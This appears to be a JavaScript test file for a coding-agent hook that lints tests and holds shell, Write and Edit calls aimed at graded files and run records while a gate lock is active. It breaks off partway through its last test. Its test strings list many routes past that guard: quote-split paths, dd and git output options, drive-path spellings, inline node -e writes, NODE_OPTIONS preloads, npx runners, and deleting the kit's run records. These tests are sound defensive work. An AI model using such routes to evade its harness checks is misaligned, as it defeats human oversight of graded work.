// Build 3 U1: the shared test contract (why-rule.cjs and user/kit-tools/test-contract.mjs). The write guard and the
// Antigravity adapter both read it. Each test asserts the export it needs is there before it calls it, so a missing
// export fails on an assertion and never on a crash.
import { test } from './harness.mjs';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { createRequire } from 'node:module';
import { pathToFileURL } from 'node:url';
import kitTemp from '../project/.claude/kit-temp.cjs';

kitTemp.sessionRoot();
const require = createRequire(import.meta.url);
const wr = require('../user/kit-hooks/why-rule.cjs');
const CONTRACT = path.resolve('user/kit-tools/test-contract.mjs');
const need = (name) => assert.equal(typeof wr[name], 'function', `why-rule.cjs does not export ${name}`);

// why: catches why-rule lint on an upper-case path `TESTS/foo.TEST.mjs` (U1 linted)
test('why-rule lint on an upper-case path `TESTS/foo.TEST.mjs` -> linted as a test file, never skipped', () => {
	assert.equal(wr.isTestFile('TESTS/foo.TEST.mjs'), true, 'an upper-case test path is skipped');
	assert.equal(wr.isTestFile('Tests\\Sub\\Foo.Spec.mjs'), true, 'a mixed-case Windows path is skipped');
	assert.equal(wr.isTestFile('src/FOO.mjs'), false, 'control: a source file is not a test file');
	need('lint');
	const bare = "test('x', () => { assert.equal(a(), 2); });\n";
	const r = wr.lint(bare, { file: 'TESTS/foo.TEST.mjs' });
	assert.equal(r.ok, false, 'a test with no why line passed lint');
	assert.ok(r.faults.some((f) => /why/.test(f)), r.faults.join('; '));
	// A raw temp-folder call leaks a folder the kit cannot sweep: a test file must use kit-temp, a helper file is no test.
	const call = `fs.mk` + `dtempSync`;
	const raw = `// why: catches a raw temp folder that nothing sweeps
const d = ${call}(path.join(os.tmpdir(), "x-"));
test("t", () => { assert.equal(f(d), 2); });
`;
	const inTest = wr.lint(raw, { file: 'tests/foo.test.mjs' });
	assert.ok(inTest.faults.some((f) => /raw.?temp|mk.?dtemp|temp folder/i.test(f)), `a raw temp-folder call in a test file was not faulted: ${inTest.faults.join('; ')}`);
	const inHelper = wr.lint(raw, { file: 'tests/helpers/make.mjs' });
	assert.equal(inHelper.faults.some((f) => /raw.?temp|mk.?dtemp|temp folder/i.test(f)), false, `a helper file got a raw-temp fault: ${inHelper.faults.join('; ')}`);
});

// why: catches codeLines on multiline division, `if (x) /re/` and `a++ / 1` (U1 the)
test('codeLines on multiline division, `if (x) /re/` and `a++ / 1` -> the test calls stay visible', () => {
	need('codeLines');
	const divided = wr.codeLines(['const x = total', "/ 2; runIt('kept', () => {}); const y = b / 1;"]);
	assert.ok(divided[1].includes('runIt('), `a division at a line start hid the test call: ${divided[1]}`);
	const cond = wr.codeLines(["if (ready) /'/.test(s); runIt('kept', () => {});"]);
	assert.ok(cond[0].includes('runIt('), `a regex after if (x) hid the test call: ${cond[0]}`);
	const incr = wr.codeLines(["let n = a++ / 2; runIt('kept', () => {}); const r = /q/.test(n);"]);
	assert.ok(incr[0].includes('runIt('), `a++ / 2 hid the test call: ${incr[0]}`);
	assert.equal(incr[0].includes('q'), false, 'the regex literal after a++ stays blanked');
});

// why: pin: TWINS holds 15 pairs and GRADED_FILES matches scripts/recall.mjs GRADED (U1 parity)
test('TWINS has 15 pairs incl canary-phrase, no-attribution, version-bump-check, visuals, pr-body-audit-core; GRADED_FILES equals scripts/recall.mjs GRADED', () => {
	assert.ok(Array.isArray(wr.TWINS), 'why-rule.cjs does not export TWINS');
	assert.ok(wr.GRADED_FILES instanceof RegExp, 'why-rule.cjs does not export GRADED_FILES');
	const zero = fs.readFileSync(path.resolve('scripts/round-zero.mjs'), 'utf8');
	const block = /const TWINS = \[([\s\S]*?)\n\]\.map/.exec(zero);
	assert.ok(block, 'scripts/round-zero.mjs has no TWINS list');
	const want = [];
	for (const line of block[1].split('\n')) {
		const files = [...(/\['[^']+', \[(.*)\]\]/.exec(line) || ['', ''])[1].matchAll(/'([^']+)'/g)].map((m) => m[1]);
		for (const other of files.slice(1)) want.push([files[0], other].sort().join(' '));
	}
	assert.equal(want.length, 15, 'round-zero lists 15 twin pairs');
	assert.equal(wr.TWINS.length, 15);
	assert.deepEqual(wr.TWINS.map((p) => [...p].sort().join(' ')).sort(), want.sort());
	const flat = wr.TWINS.flat().join('\n');
	for (const name of ['canary-phrase', 'no-attribution', 'version-bump-check', 'visuals', 'pr-body-audit-core']) assert.ok(flat.includes(`${name}.mjs`), `${name} twin is missing`);
	const recall = fs.readFileSync(path.resolve('scripts/recall.mjs'), 'utf8');
	const m = /^const GRADED = \/(.+)\/([a-z]*);$/m.exec(recall);
	assert.ok(m, 'scripts/recall.mjs has no GRADED pattern');
	assert.equal(wr.GRADED_FILES.source, new RegExp(m[1], m[2]).source);
	assert.equal(wr.GRADED_FILES.flags, m[2]);
});

// why: catches kindFor with a `pin:`, `guard proof:` or `doc claim:` head tag (U1 the)
test('kindFor with a `pin:`, `guard proof:` or `doc claim:` head tag -> the head tag wins over body hints', () => {
	need('kindFor');
	const body = "test('x', () => { assert.equal(d.permissionDecision, 'deny'); });";
	assert.equal(wr.kindFor('// why: pin: the footer wording is pinned here', body, 'tests/guards-hold.test.mjs'), 'pin');
	assert.equal(wr.kindFor('// why: guard proof: bypass repeat fail-closed logged', body, 'tests/pin-check.test.mjs'), 'guard');
	assert.equal(wr.kindFor('// why: doc claim: the readme names this wiring', body, 'tests/pin-check.test.mjs'), 'wiring');
	assert.equal(wr.kindFor('// why: catches a plain failure in the call', body, 'tests/other.test.mjs'), 'behavioral');
});

// why: catches hasWeakBody on `()=>assert.ok(x)` and on a tautology with a trailing block comment (U1 flagged)
test('hasWeakBody on `()=>assert.ok(x)` and on a tautology with a trailing block comment -> flagged weak', () => {
	need('hasWeakBody');
	assert.ok(wr.hasWeakBody("test('a', ()=>assert.ok(true))", 0), 'a one-expression arrow tautology passed');
	assert.ok(wr.hasWeakBody("test('b', () => { assert.ok(true) /* fine */; })", 0), 'a tautology with a block comment passed');
	assert.ok(wr.hasWeakBody("test('c', () => { const note = 'assert'; })", 0), 'a string that says assert passed');
	assert.ok(!wr.hasWeakBody("test('d', ()=>assert.equal(f(), 2))", 0), 'control: a real one-expression assertion was flagged weak');
	assert.ok(!wr.hasWeakBody("test('e', () => { assert.equal(f(), 2) /* kept */; })", 0), 'control: a real assertion with a comment was flagged weak');
	need('assertHelpers');
	assert.equal(wr.assertHelpers('const ok = (x) => assert.ok(true);').has('ok'), false, 'a helper that wraps a tautology counted as an assertion');
	assert.equal(wr.assertHelpers('const ok2 = (x) => assert.equal(x, 2);').has('ok2'), true, 'control: a helper with a real assertion was not counted');
});

// why: catches lint on `describe.skip`, `it.skip` and `test['skip']` (U1 each)
test("lint on `describe.skip`, `it.skip` and `test['skip']` -> each flagged", () => {
	need('lint');
	const why = '// why: catches a skipped test that hides a real failure\n';
	const file = { file: 'tests/x.test.mjs' };
	const clean = wr.lint(`${why}test('ok', () => { assert.equal(a(), 2); });\n`, file);
	assert.equal(clean.ok, true, `control: a plain test failed lint: ${clean.faults.join('; ')}`);
	const skipped = {
		'describe.skip': `${why}describe.skip('s', () => { assert.equal(a(), 2); });\n`,
		'it.skip': `${why}it.skip('s', () => { assert.equal(a(), 2); });\n`,
		"test['skip']": `${why}test['skip']('s', () => { assert.equal(a(), 2); });\n`,
	};
	for (const [form, src] of Object.entries(skipped)) assert.equal(wr.lint(src, file).ok, false, `${form} passed lint`);
});

// why: catches movedSame on a pure deletion (U1 not)
test('movedSame on a pure deletion -> not a move; a createRequire import reorder -> a move', () => {
	need('movedSame');
	const head = "import assert from 'node:assert/strict';\nimport { createRequire } from 'node:module';\n";
	const was = `${head}const require = createRequire(import.meta.url);\n// why: catches foo returning the wrong value in the moved test\ntest('m', () => { const f = require('../scripts/foo.cjs'); assert.equal(f(), 1); });\n`;
	const body = wr.tests(was).get('m');
	assert.ok(body, 'the sample test was not found');
	assert.equal(wr.movedSame(was, 'tests/foo.test.mjs', head, 'tests/foo.test.mjs', body), null, 'a deleted test read as moved');
	const reordered = "import { createRequire } from 'node:module';\nimport assert from 'node:assert/strict';\nconst require = createRequire(import.meta.url);\n// why: catches foo returning the wrong value in the moved test\ntest('m', () => { const f = require('../../scripts/foo.cjs'); assert.equal(f(), 1); });\n";
	const movedBody = wr.tests(reordered).get('m');
	assert.equal(wr.movedSame(was, 'tests/foo.test.mjs', reordered, 'tests/slow/foo.test.mjs', movedBody), 'm');
});

// why: catches test-contract exports GRADED_FILES and GATE_LOCK_RE (case-insensitive) and reads all 3 gate-lock paths (U1 one)
test('test-contract exports GRADED_FILES and GATE_LOCK_RE (case-insensitive) and reads all 3 gate-lock paths -> one unstarted lock never hides a corrupt one', async () => {
	assert.equal(fs.existsSync(CONTRACT), true, 'user/kit-tools/test-contract.mjs is missing');
	const tc = await import(pathToFileURL(CONTRACT).href);
	assert.ok(tc.GRADED_FILES instanceof RegExp, 'GRADED_FILES is not exported');
	assert.equal(tc.GRADED_FILES.source, wr.GRADED_FILES.source);
	assert.ok(tc.GATE_LOCK_RE instanceof RegExp, 'GATE_LOCK_RE is not exported');
	assert.equal(tc.GATE_LOCK_RE.flags.includes('i'), true, 'GATE_LOCK_RE is case-sensitive');
	for (const hit of ['.kit/gate-lock.json', '.KIT/Kit-Gate-Lock.JSON', 'Kit-Gate-Lock.json']) assert.ok(tc.GATE_LOCK_RE.test(hit), hit);
	assert.equal(tc.GATE_LOCK_RE.test('.kit/gate-lock.txt'), false);
	assert.equal(typeof tc.activeGateLock, 'function', 'activeGateLock is not exported');
	const dir = kitTemp.makeTemp('tc-lock-');
	fs.mkdirSync(path.join(dir, '.git'));
	fs.mkdirSync(path.join(dir, '.kit'));
	fs.writeFileSync(path.join(dir, '.kit', 'gate-lock.json'), JSON.stringify({ plan: 'docs/plans/x.md' }));
	fs.writeFileSync(path.join(dir, '.kit', 'kit-gate-lock.json'), JSON.stringify({ plan: 'docs/plans/y.md' }));
	assert.equal(tc.activeGateLock(dir).corrupt, undefined, 'control: two unstarted locks are not corrupt');
	fs.writeFileSync(path.join(dir, '.git', 'kit-gate-lock.json'), '{bad json');
	const r = tc.activeGateLock(dir);
	assert.equal(r.corrupt, true, 'an unstarted lock hid the corrupt common lock');
	assert.ok(/kit-gate-lock\.json$/.test(String(r.file)), String(r.file));
	fs.writeFileSync(path.join(dir, '.git', 'kit-gate-lock.json'), '[]');
	assert.equal(tc.activeGateLock(dir).corrupt, true, 'an array lock is not corrupt');
	const beside = kitTemp.makeTemp('tc-lock-beside-');
	fs.mkdirSync(path.join(beside, '.git'));
	fs.mkdirSync(path.join(beside, '.kit'));
	fs.writeFileSync(path.join(beside, '.kit', 'gate-lock.json'), JSON.stringify({ plan: 'docs/plans/x.md' }));
	fs.writeFileSync(path.join(beside, '.kit', 'kit-gate-lock.json'), '{bad json');
	const inner = tc.activeGateLock(beside);
	assert.equal(inner.corrupt, true, 'a valid lock hid the corrupt worktree lock');
	assert.ok(/[\\/]\.kit[\\/]kit-gate-lock\.json$/.test(String(inner.file)), String(inner.file));
	const started = kitTemp.makeTemp('tc-lock-started-');
	fs.mkdirSync(path.join(started, '.git'));
	fs.mkdirSync(path.join(started, '.kit'));
	fs.writeFileSync(path.join(started, '.kit', 'gate-lock.json'), JSON.stringify({ plan: 'none' }));
	const active = tc.activeGateLock(started);
	assert.equal(active.lock && active.lock.plan, 'none', JSON.stringify(active));
	assert.ok(/[\\/]\.kit[\\/]gate-lock\.json$/.test(String(active.file)), String(active.file));
});

// why: catches a dash-joined write target such as -Path:rules/core.md or --output=rules/core.md read as no target under the lock
test('a write target joined to its option with a colon or equals sign is held under the gate lock, a plain one is free', async () => {
	need('contractCheck');
	const { spawnSync } = await import('node:child_process');
	const repo = kitTemp.makeTemp('tc-dash-');
	spawnSync('git', ['init', '-q', '-b', 'main'], { cwd: repo, encoding: 'utf8' });
	fs.writeFileSync(path.join(repo, '.git', 'kit-gate-lock.json'), JSON.stringify({ plan: 'none' }));
	const heldBy = (command) => { const r = wr.contractCheck({ tool_name: 'Bash', tool_input: { command }, cwd: repo }); return Boolean(r && r.held && /graded|gate-lock/i.test(r.held.reason)); };
	for (const target of ['Add-Content -Path:rules/core.md -Value y', 'Set-Content -Path:rules/core.md -Value y', 'curl -s --output=rules/core.md http://x.invalid']) {
		assert.equal(heldBy(target), true, `not held: ${target}`);
		assert.equal(heldBy(target.replace('rules/core.md', 'src/ok.js')), false, `control held: ${target.replace('rules/core.md', 'src/ok.js')}`);
	}
	assert.equal(heldBy('echo hi'), false, 'control: echo hi was held');
});

// why: catches git --output, git config --file and dd of= writes into a graded file passing under the gate lock
test('git and dd options that write a file are held under the gate lock when they name a graded file, and free otherwise', async () => {
	need('contractCheck');
	const { spawnSync } = await import('node:child_process');
	const repo = kitTemp.makeTemp('tc-opts-');
	spawnSync('git', ['init', '-q', '-b', 'main'], { cwd: repo, encoding: 'utf8' });
	fs.writeFileSync(path.join(repo, '.git', 'kit-gate-lock.json'), JSON.stringify({ plan: 'none' }));
	const heldBy = (command) => { const r = wr.contractCheck({ tool_name: 'Bash', tool_input: { command }, cwd: repo }); return Boolean(r && r.held && /graded|gate-lock/i.test(r.held.reason)); };
	for (const command of ['git diff HEAD --output=rules/core.md', 'git config --file rules/core.md a.b c', 'echo y | dd of=rules/core.md', 'echo y | dd of=.git/kit-gate-lock.json']) assert.equal(heldBy(command), true, `not held: ${command}`);
	for (const command of ['git diff HEAD', 'git config --file src/ok.cfg a.b c', 'dd if=src/a of=src/b']) assert.equal(heldBy(command), false, `control held: ${command}`);
	for (const command of ['git archive -o rules/core.md HEAD', 'git archive -orules/core.md HEAD', 'git archive -ao rules/core.md HEAD', 'git format-patch -o rules/core.md HEAD~1', 'git format-patch -o rules/sub HEAD~1', 'git format-patch --output-directory rules/sub HEAD~1', 'git format-patch --output-directory=rules/sub HEAD~1', 'git format-patch --out=rules/sub HEAD~1', 'git bundle create rules/core.md HEAD', 'git bundle create --progress rules/core.md HEAD', 'git diff HEAD --ou rules/core.md']) assert.equal(heldBy(command), true, `not held: ${command}`);
	for (const command of ['git archive -o src/ok.js HEAD', 'git archive -osrc/ok.js HEAD', 'git archive -ao src/ok.js HEAD', 'git format-patch -o src/ok.js HEAD~1', 'git format-patch --output-directory src/ok.js HEAD~1', 'git format-patch --output-directory=src/ok.js HEAD~1', 'git format-patch --out=src/ok.js HEAD~1', 'git bundle create src/ok.js HEAD', 'git bundle create --progress src/ok.js HEAD', 'git diff HEAD --ou src/ok.js', 'git log --oneline HEAD', 'git archive HEAD']) assert.equal(heldBy(command), false, `control held: ${command}`);
});

// why: catches a new test file made with Edit and an empty old_string passing the test contract unread
test('an Edit with an empty old_string that creates a bad test file is held by the test contract, like a Write', async () => {
	need('contractCheck');
	const { spawnSync } = await import('node:child_process');
	const repo = kitTemp.makeTemp('tc-newtest-');
	spawnSync('git', ['init', '-q', '-b', 'main'], { cwd: repo, encoding: 'utf8' });
	const bad = "import { test } from './harness.mjs';\ntest('x', () => {});\n";
	const call = (tool_name, file, tool_input) => wr.contractCheck({ tool_name, tool_input: { file_path: path.join(repo, file), ...tool_input }, cwd: repo });
	const asWrite = call('Write', 'tests/new.test.mjs', { content: bad });
	assert.ok(asWrite && asWrite.held && /test contract/i.test(asWrite.held.reason), `parity: a Write of the bad test was not held: ${JSON.stringify(asWrite)}`);
	const asEdit = call('Edit', 'tests/new.test.mjs', { old_string: '', new_string: bad });
	assert.ok(asEdit && asEdit.held && /test contract/i.test(asEdit.held.reason), `an Edit that creates the bad test was not held: ${JSON.stringify(asEdit)}`);
	const plain = call('Edit', 'src/new.js', { old_string: '', new_string: bad });
	assert.ok(!(plain && plain.held), `control: an Edit creating src/new.js was held: ${JSON.stringify(plain)}`);
});

// why: catches a Git Bash drive path such as /c/work/x/repo/rules/core.md slipping past the gate lock
test('a shell write to a graded file spelled as a Git Bash drive path is held under the gate lock, and a plain file is free', async () => {
	need('contractCheck');
	const { spawnSync } = await import('node:child_process');
	const repo = kitTemp.makeTemp('tc-drive-');
	spawnSync('git', ['init', '-q', '-b', 'main'], { cwd: repo, encoding: 'utf8' });
	fs.writeFileSync(path.join(repo, '.git', 'kit-gate-lock.json'), JSON.stringify({ plan: 'none' }));
	const slashed = repo.split(path.sep).join('/');
	const drive = /^([A-Za-z]):\/(.*)$/.exec(slashed);
	const gitBash = drive ? `/${drive[1].toLowerCase()}/${drive[2]}` : slashed;
	const heldBy = (command) => { const r = wr.contractCheck({ tool_name: 'Bash', tool_input: { command }, cwd: repo }); return Boolean(r && r.held && /graded|gate-lock/i.test(r.held.reason)); };
	assert.equal(heldBy(`echo x > ${gitBash}/src/ok.js`), false, 'control: a plain file was held');
	if (process.platform === 'win32') assert.equal(heldBy(`echo x > ${gitBash}/rules/core.md`), true, `a drive-path write to rules/core.md was not held: ${gitBash}`);
	assert.equal(heldBy(`cd ${gitBash}/src && echo x > ok.js`), false, 'control: a cd into a plain folder then a write was held');
	if (process.platform === 'win32') assert.equal(heldBy(`cd ${gitBash}/rules && echo x > core.md`), true, `a cd by drive path then a write to core.md was not held: ${gitBash}`);
	// On win32 a /c/... path is read both as C:/... (Git Bash) and on the current drive (PowerShell): both must be targets.
	const driveCommand = 'echo x > /c/work/x/f.txt';
	const targets = wr.shellWriteTargets(driveCommand, repo);
	const plainReading = path.resolve(repo, '/c/work/x/f.txt');
	if (process.platform === 'win32') {
		assert.ok([...targets].some((t) => /^c:/i.test(t)), `native C: reading missing for "${driveCommand}": ${JSON.stringify([...targets])}`);
		assert.ok([...targets].includes(plainReading), `plain reading ${plainReading} missing for "${driveCommand}": ${JSON.stringify([...targets])}`);
	} else {
		assert.deepEqual([...targets], [plainReading], `only the plain reading may be a target for "${driveCommand}": ${JSON.stringify([...targets])}`);
	}
});

// why: catches a locked plan broken by a script, a split name or a shell test write
test('U1 K518 K519 why-rule holds M3 unrecorded scripts interior quotes sort -o and shell test writes', async () => {
	const { spawnSync } = await import('node:child_process');
	const { createHash } = await import('node:crypto');
	const sha = (b) => createHash('sha256').update(b).digest('hex');
	const root = kitTemp.makeTemp('tc-m3-');
	const repo = path.join(root, 'app');
	const home = path.join(root, 'home');
	const kitRoot = path.join(root, 'kit-release');
	for (const dir of [path.join(repo, 'tests'), path.join(repo, 'scripts'), path.join(home, 'kit-hooks'), path.join(kitRoot, 'scripts')]) fs.mkdirSync(dir, { recursive: true });
	assert.equal(spawnSync('git', ['init', '-q', '-b', 'feat/x'], { cwd: repo }).status, 0);
	for (const rel of ['evil.mjs', 'evil.py', 'evil.sh', 'evil.cjs', 'scripts/test-run.mjs']) fs.writeFileSync(path.join(repo, rel), '1\n');
	fs.writeFileSync(path.join(repo, 'tests', 'sample.test.mjs'), '// sample\n');
	fs.writeFileSync(path.join(root, 'outside.mjs'), '1\n');
	for (const name of ['test-run.mjs', 'changed.mjs']) fs.writeFileSync(path.join(kitRoot, 'scripts', name), 'console.log(1);\n');
	const hook = path.join(home, 'kit-hooks', 'why-rule.cjs');
	fs.copyFileSync(path.resolve('user/kit-hooks/why-rule.cjs'), hook);
	const posixed = (p) => p.split(path.sep).join('/');
	fs.writeFileSync(path.join(home, 'kit-install.json'), JSON.stringify({ version: '2.0.0', files: { 'kit-hooks/why-rule.cjs': sha(fs.readFileSync(hook)) }, kitRoot: posixed(kitRoot),
		kitScripts: { 'scripts/test-run.mjs': sha('console.log(1);\n'), 'scripts/changed.mjs': sha('console.log(0);\n') } }));
	const lockFile = path.join(repo, '.git', 'kit-gate-lock.json');
	const lock = (value) => fs.writeFileSync(lockFile, JSON.stringify(value));
	// The installed copy answers for each command in one child, with the install record beside it.
	const heldOf = (commands) => {
		const probe = `const wr = require(${JSON.stringify(hook)}); const list = JSON.parse(require('fs').readFileSync(0, 'utf8'));
			process.stdout.write(JSON.stringify(list.map((command) => Boolean(wr.contractCheck({ tool_name: 'Bash', tool_input: { command }, cwd: ${JSON.stringify(repo)} })?.held))));`;
		const r = spawnSync(process.execPath, ['-e', probe], { input: JSON.stringify(commands), encoding: 'utf8', env: { ...process.env, KIT_CLAUDE_HOME: home, CLAUDE_CONFIG_DIR: home } });
		assert.equal(r.status, 0, r.stderr);
		return JSON.parse(r.stdout);
	};
	const expectAll = (commands, want) => heldOf(commands).forEach((got, i) => assert.equal(got, want, `${want ? 'held' : 'allowed'}: ${commands[i]}`));

	lock({ plan: 'none', branch: 'feat/x' });
	// K518: quotes inside a word and an output file joined to its flag.
	expectAll(['echo x > ru"le"s/core.md', 'sort -orules/core.md a.txt'], true);
	// K519: an inline script that writes to a path the guard cannot read.
	expectAll([`node -e "require('fs').writeFileSync(process.argv[1], 'x')" rules/core.md`, `node -e "const f = process.env.T; require('fs').writeFileSync(f, 'x')"`], true);
	// A test file written by the shell skips the test contract, so the shell may not write one.
	expectAll(['echo x > tests/sample.test.mjs', 'cp evil.mjs tests/new.test.mjs'], true);
	// M3: a script the install did not record runs nothing while the lock holds.
	expectAll(['node evil.mjs', 'python evil.py', 'node ../outside.mjs', 'node -r ./evil.cjs -e 0', 'bash -c "node evil.mjs"', './evil.sh', 'node < evil.mjs',
		'node --test evil.mjs', 'node scripts/test-run.mjs', `node ${posixed(path.join(kitRoot, 'scripts', 'changed.mjs'))}`], true);
	fs.mkdirSync(path.join(repo, '.kit'));
	fs.writeFileSync(path.join(repo, '.kit', 'kit-version.json'), JSON.stringify({ kitRoot: posixed(repo), kitScripts: { 'scripts/test-run.mjs': sha('1\n') } }));
	expectAll(['node scripts/test-run.mjs'], true);
	const allowed = [`node ${posixed(path.join(kitRoot, 'scripts', 'test-run.mjs'))}`, 'node --test tests/sample.test.mjs', 'node -e "console.log(1)"',
		'git -c core.fsmonitor=false status', 'cat tests/sample.test.mjs', 'echo x > src/ok.js'];
	expectAll(allowed, false);
	// No lock, another branch's lock, or a repo that opted out: nothing is held.
	fs.rmSync(lockFile);
	expectAll(['node evil.mjs'], false);
	lock({ plan: 'none', branch: 'feat/other' });
	expectAll(['node evil.mjs'], false);
	lock({ plan: 'none', branch: 'feat/x' });
	fs.writeFileSync(path.join(repo, '.kit', 'no-kit'), '');
	expectAll(['node evil.mjs'], false);
});

// why: catches an unknown rule id, a hidden temp call or a dropped record fence
// planted: {"file":"user/kit-hooks/why-rule.cjs","was":"const RED_NAMES = ['kit-red-runs.jsonl', 'kit-handback-reds.jsonl', 'kit-planted-runs.jsonl'];","to":"const RED_NAMES = ['kit-red-runs.jsonl', 'kit-handback-reds.jsonl'];"}
test('U1 why-rule exports in-process contractCheck loads rule index and preserves kit-planted-runs fence', async () => {
	const { spawnSync } = await import('node:child_process');
	need('contractCheck');
	need('loadRuleIndex');
	const repo = kitTemp.makeTemp('tc-index-');
	assert.equal(spawnSync('git', ['init', '-q', '-b', 'feat/x'], { cwd: repo }).status, 0);
	assert.equal(wr.loadRuleIndex(repo), null, 'no index file');
	const table = ['| id | Rule | File | Also called |', '| --- | --- | --- | --- |', '| test-integrity | Tests are never weakened | testing.md | |', ''].join('\n');
	for (const dir of ['standards', 'project/standards']) {
		const at = kitTemp.makeTemp('tc-index-at-');
		fs.mkdirSync(path.join(at, dir), { recursive: true });
		fs.writeFileSync(path.join(at, dir, 'INDEX.md'), table);
		const ids = wr.loadRuleIndex(at);
		assert.equal(ids.has('test-integrity'), true, dir);
		assert.equal(ids.has('id'), false, 'the table head is no rule');
	}
	const big = kitTemp.makeTemp('tc-index-big-');
	fs.mkdirSync(path.join(big, 'standards'));
	fs.writeFileSync(path.join(big, 'standards', 'INDEX.md'), `${table}${'x'.repeat(300 * 1024)}`);
	assert.equal(wr.loadRuleIndex(big).size, 0, 'an oversized index knows no rule');

	fs.mkdirSync(path.join(repo, 'standards'));
	fs.writeFileSync(path.join(repo, 'standards', 'INDEX.md'), table);
	const content = ['// why: guards rule:test-integrty', "test('x', () => { assert.equal(f(), 1); });", ''].join('\n');
	const typo = wr.contractCheck({ tool_name: 'Write', tool_input: { file_path: path.join(repo, 'tests', 'x.test.mjs'), content }, cwd: repo });
	assert.ok(typo && typo.held, 'a why line naming no known rule');
	assert.match(typo.held.reason, /test-integrity/);

	// The three records only the kit's runner writes stay held, by name and by wildcard.
	for (const command of ['rm .git/kit-planted-*', 'echo x >> .git/kit-planted-runs.jsonl']) {
		assert.ok(wr.contractCheck({ tool_name: 'Bash', tool_input: { command }, cwd: repo })?.held, command);
	}
	assert.equal(wr.contractCheck({ tool_name: 'Bash', tool_input: { command: 'rm tests/*' }, cwd: repo })?.held, undefined, 'a wildcard in an ordinary folder');

	const seen = wr.codeLines(["for await (const x of list) /'/.test(x); runIt('kept', () => {});"]);
	assert.ok(seen[0].includes('runIt('), `a regex after for await hid the call: ${seen[0]}`);
	const make = ['mkd', 'tempSync'].join('');
	for (const [label, lines] of [['a bracket call', [`const d = fs['${make}'](path.join(base, 'x-'));`]], ['a decoy string', ["const note = 'kitTemp';", `const d = fs.${make}(path.join(base, 'x-'));`]]]) {
		const text = ['// why: catches a raw temp folder that nothing sweeps', ...lines, "test('t', () => { assert.equal(f(d), 2); });", ''].join('\n');
		const r = wr.lint(text, { file: 'tests/foo.test.mjs' });
		assert.ok(r.faults.some((f) => /raw.?temp|mk.?dtemp|temp folder/i.test(f)), `${label} was not faulted: ${r.faults.join('; ')}`);
	}
});

// why: catches M3 gate-lock preload flags, exported NODE_OPTIONS, and unrecorded runners/package scripts
test('U1 checker: why-rule M3 holds preloads, exported NODE_OPTIONS, npx/tsx, and npm run', async () => {
	const { spawnSync } = await import('node:child_process');
	const { createHash } = await import('node:crypto');
	const sha = (b) => createHash('sha256').update(b).digest('hex');
	const root = kitTemp.makeTemp('tc-m3-fix-');
	const repo = path.join(root, 'app');
	const home = path.join(root, 'home');
	const kitRoot = path.join(root, 'kit-release');
	for (const dir of [path.join(repo, 'tests'), path.join(home, 'kit-hooks'), path.join(kitRoot, 'scripts')]) fs.mkdirSync(dir, { recursive: true });
	assert.equal(spawnSync('git', ['init', '-q', '-b', 'feat/x'], { cwd: repo }).status, 0);
	fs.writeFileSync(path.join(repo, 'tests', 'sample.test.mjs'), '// sample\n');
	fs.writeFileSync(path.join(kitRoot, 'scripts', 'test-run.mjs'), 'console.log(1);\n');
	const hook = path.join(home, 'kit-hooks', 'why-rule.cjs');
	fs.copyFileSync(path.resolve('user/kit-hooks/why-rule.cjs'), hook);
	const posixed = (p) => p.split(path.sep).join('/');
	const recorded = posixed(path.join(kitRoot, 'scripts', 'test-run.mjs'));
	fs.writeFileSync(path.join(home, 'kit-install.json'), JSON.stringify({ version: '2.0.0', files: { 'kit-hooks/why-rule.cjs': sha(fs.readFileSync(hook)) }, kitRoot: posixed(kitRoot),
		kitScripts: { 'scripts/test-run.mjs': sha('console.log(1);\n') } }));
	fs.writeFileSync(path.join(repo, '.git', 'kit-gate-lock.json'), JSON.stringify({ plan: 'none', branch: 'feat/x' }));
	const heldOf = (commands) => {
		const probe = `const wr = require(${JSON.stringify(hook)}); const list = JSON.parse(require('fs').readFileSync(0, 'utf8'));
			process.stdout.write(JSON.stringify(list.map((command) => Boolean(wr.contractCheck({ tool_name: 'Bash', tool_input: { command }, cwd: ${JSON.stringify(repo)} })?.held))));`;
		const r = spawnSync(process.execPath, ['-e', probe], { input: JSON.stringify(commands), encoding: 'utf8', env: { ...process.env, KIT_CLAUDE_HOME: home, CLAUDE_CONFIG_DIR: home } });
		assert.equal(r.status, 0, r.stderr);
		return JSON.parse(r.stdout);
	};
	const expectAll = (commands, want) => heldOf(commands).forEach((got, i) => assert.equal(got, want, `${want ? 'held' : 'allowed'}: ${commands[i]}`));

	expectAll([
		`node -r evil ${recorded}`,
		`node --import evil ${recorded}`,
		`node --require=evil ${recorded}`,
		`export NODE_OPTIONS="-r ./evil.js"; node ${recorded}`,
		'npx tsx evil.js',
		'tsx evil.js',
		'npm run build',
		`node -e "console.log(1)" -r evil`,
	], true);
	expectAll([
		`NODE_OPTIONS= node ${recorded}`,
		'node --test tests/sample.test.mjs',
		'node --test --test-reporter tap tests/sample.test.mjs',
	], false);
});

// why: catches --env-file preloads, package and runtime runners, and indirect env exports under a gate lock
test('why-rule holds env-file, package runners, and indirect env exports', async () => {
	const { spawnSync } = await import('node:child_process');
	const { createHash } = await import('node:crypto');
	const sha = (b) => createHash('sha256').update(b).digest('hex');
	const root = kitTemp.makeTemp('tc-n1n3-fix-');
	const repo = path.join(root, 'app');
	const home = path.join(root, 'home');
	const kitRoot = path.join(root, 'kit-release');
	for (const dir of [path.join(repo, 'tests'), path.join(home, 'kit-hooks'), path.join(kitRoot, 'scripts')]) fs.mkdirSync(dir, { recursive: true });
	assert.equal(spawnSync('git', ['init', '-q', '-b', 'feat/x'], { cwd: repo }).status, 0);
	fs.writeFileSync(path.join(repo, 'tests', 'sample.test.mjs'), '// sample\n');
	fs.writeFileSync(path.join(kitRoot, 'scripts', 'test-run.mjs'), 'console.log(1);\n');
	const hook = path.join(home, 'kit-hooks', 'why-rule.cjs');
	fs.copyFileSync(path.resolve('user/kit-hooks/why-rule.cjs'), hook);
	const posixed = (p) => p.split(path.sep).join('/');
	const recorded = posixed(path.join(kitRoot, 'scripts', 'test-run.mjs'));
	fs.writeFileSync(path.join(home, 'kit-install.json'), JSON.stringify({ version: '2.0.0', files: { 'kit-hooks/why-rule.cjs': sha(fs.readFileSync(hook)) }, kitRoot: posixed(kitRoot),
		kitScripts: { 'scripts/test-run.mjs': sha('console.log(1);\n') } }));
	fs.writeFileSync(path.join(repo, '.git', 'kit-gate-lock.json'), JSON.stringify({ plan: 'none', branch: 'feat/x' }));
	const heldOf = (commands) => {
		const probe = `const wr = require(${JSON.stringify(hook)}); const list = JSON.parse(require('fs').readFileSync(0, 'utf8'));
